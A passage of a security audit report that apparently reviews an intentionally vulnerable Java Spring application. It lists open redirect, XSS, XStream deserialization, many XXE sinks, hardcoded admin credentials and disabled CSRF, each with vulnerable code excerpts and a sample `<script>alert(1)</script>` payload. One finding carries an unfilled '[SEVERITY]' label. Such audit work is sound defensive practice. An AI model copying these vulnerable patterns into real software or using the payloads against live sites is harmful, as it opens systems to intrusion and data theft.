response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with the raw user-supplied parameter, producing a 302 to an arbitrary attacker-chosen destination. This is a classic open redirect with the same phishing/abuse impact.

### [MEDIUM] Arbitrary internal forward via user-controlled path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The `url` parameter is passed directly to `getRequestDispatcher`, allowing the attacker to forward the request to any internal path within the application (e.g. `/admin`, internal error pages, or other endpoints that are not directly reachable or are intended to be internal). This bypasses intended access boundaries and can expose internal functionality or data.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped `xss` parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The request parameter is returned verbatim in the response body with no output encoding or sanitization. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and, when the response is rendered as HTML (or the content type is not forced to a non-rendering type), the injected markup/script executes in the victim's browser, enabling session theft, phishing, or arbitrary client-side actions.

### [HIGH] Stored XSS via unescaped cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
and
```
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: User-controlled input is persisted in a cookie and later read back and returned unescaped. Any value stored (e.g. `<script>alert(1)</script>`) is reflected to every subsequent visitor of `/xss/stored/show`, executing attacker-controlled script in their browser. The cookie is also set without `HttpOnly`, `Secure`, or `SameSite` attributes, so it is readable from JavaScript and sent over insecure contexts.

### [LOW] Cookie set without security attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The cookie is created with no `HttpOnly`, `Secure`, or `SameSite` flags. It is accessible to client-side scripts (increasing the impact of any XSS) and is transmitted over plain HTTP without protection.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unrestricted XStream deserialization of attacker-controlled XML (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw request body (`WebUtils.getRequestBody(request)`) and deserializes it with XStream while granting `AnyTypePermission.ANY`. An unauthenticated attacker can POST a crafted XML payload that instantiates and invokes arbitrary classes/gadget chains on the server, leading to remote code execution. The comment claiming this is a fix is misleading; the permission setting makes all XStream versions affected.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via XMLReaderFactory without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled request body with a default XMLReader that allows external general/parameter entities and DOCTYPE declarations. An attacker can supply a DTD with external entities to read local files or trigger out-of-band requests.

### [HIGH] XXE via jdom2 SAXBuilder without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Default SAXBuilder does not disable DOCTYPE/external entities, so a crafted XML payload can resolve external entities, enabling local file disclosure and SSRF.

### [HIGH] XXE via dom4j SAXReader without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The default SAXReader processes external entities, allowing attacker-controlled XML to read arbitrary files or make outbound requests.

### [HIGH] XXE via SAXParserFactory without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No features are set on the factory, so external entities and DOCTYPE declarations are honored; attacker-supplied XML can trigger XXE.

### [HIGH] XXE via commons-digester Digester without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Default Digester uses a parser that allows external entities, so attacker-controlled XML can be used for XXE.

### [CRITICAL] XXE via DocumentBuilderFactory with echoed parsed content
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The factory is not configured to disable DOCTYPE/external entities, and the endpoint returns the parsed node text (and exception messages) in the response, making blind XXE directly exploitable for local file disclosure.

### [HIGH] XXE/XInclude via DocumentBuilderFactory with XInclude enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude is enabled with no DOCTYPE/external-entity restrictions, so attacker-controlled XML can include local files or remote resources.

### [HIGH] XXE via SAXParserFactory/XMLReader without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No security features are set, so the XMLReader honors external entities and DOCTYPE declarations, enabling XXE.

### [HIGH] XXE via dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: parseText uses a default parser that processes external entities, so attacker-supplied XML can trigger XXE.

### [HIGH] XXE via xmlbeam @XBRead XPath projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:435`
- **CWE**: CWE-611
- **Evidence**:
```
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The endpoint binds attacker-controlled XML/JSON payloads through xmlbeam's XPath projection without disabling external entities, allowing XXE-style file disclosure/SSRF via the XML payload.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [SEVERITY] XML External Entity (XXE) via user-controlled XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an unauthenticated multipart file upload and parses it directly with `XSSFWorkbook`. With vulnerable Apache POI versions (≤ 3.10, per the file's own comment), the underlying XML parser resolves external entities, so a crafted `.xlsx` containing a malicious `[Content_Types].xml` or sheet XML with an external entity can cause the server to read local files (e.g., `/etc/passwd`), perform SSRF against internal services, or trigger denial of service via entity expansion. The parsed content is then reflected back in the response body, enabling direct exfiltration of the resolved entity contents. The fix is to upgrade to POI ≥ 3.15 and/or explicitly disable external entities/DTDs in the parser.

_No other vulnerabilities found._

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity injection via xlsx-streamer upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` file and passes it directly to `StreamingReader` without disabling external entities/DTDs or validating the archive. A crafted workbook containing an external entity in `xl/workbook.xml` can trigger XXE during parsing, potentially disclosing local files or reaching internal resources depending on the parser and runtime. The class comment also notes the fix is to update xlsx-streamer to 2.1.0 or above, confirming the vulnerable dependency path.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials and weak passwords in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Credentials are hardcoded in source control, including an `admin` account with the trivially guessable password `admin123`. Anyone with access to the repository (or the deployed artifact) can authenticate as admin and gain full administrative access. Passwords are also stored in plaintext (no encoder configured), so they are stored/compared in cleartext.

### [HIGH] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
```
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF matcher returns `false` (i.e., no CSRF check) whenever the `joychou.security.csrf.enabled` property is absent or false, and the field defaults to `false`. If the property is not set in the deployment environment, all state-changing requests (POST/PUT/DELETE) are processed without CSRF validation, allowing cross-site request forgery against authenticated users.

### [MEDIUM] CSRF token stored in a non-HttpOnly cookie
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:68`
- **CWE**: CWE-1004
- **Evidence**:
```
.csrfTokenRepository(new CookieCsrfTokenRepository());
```
- **Explanation**: The default `CookieCsrfTokenRepository` serializes the token in a cookie readable by JavaScript (HttpOnly is not set; the commented-out line at line 71 explicitly uses `withHttpOnlyFalse()`). Any XSS in the application can read the CSRF token and defeat CSRF protection. The token should be set with HttpOnly (or the SPA should use a header-based token with a properly protected cookie).

### [LOW] CORS allows credentials with a broad/invalid origin configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```
allowOrigins.add("joychou.org");
allowOrigins.add("https://test.joychou.me");
...
configuration.setAllowCredentials(true);
```
- **Explanation**: `"joychou.org"` is not a valid origin (missing scheme), so it will never match and is dead configuration; meanwhile `https://test.joychou.me` is granted credentialed access (`setAllowCredentials(true)`). If that test origin is ever compromised or serves attacker-controlled content, it can make authenticated cross-origin requests. The origin list should be validated and restricted to exact, scheme-qualified origins.

### [LOW] Logout endpoint permitted without authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:84`
- **CWE**: CWE-306
- **Evidence**:
```
.logout().logoutUrl("/logout").permitAll().and()
```
- **Explanation**: `/logout` is permitted to all, so any unauthenticated request can trigger logout. This is a minor availability/session-management weakness (an attacker can log out a victim's session), though it does not grant access.

## src/main/resources/logback-online.xml

### [LOW] Unauthenticated JMX exposure via jmxConfigurator
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-200
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: This registers Logback MBeans with the JMX infrastructure. If JMX is reachable (locally or remotely), an attacker with JMX access can read/alter logger levels and appender state, e.g. enable DEBUG logging or change output, which can expose sensitive application data or disrupt logging. No authentication/authorization is configured here; exposure depends on the runtime JMX setup, so it should be disabled or restricted.
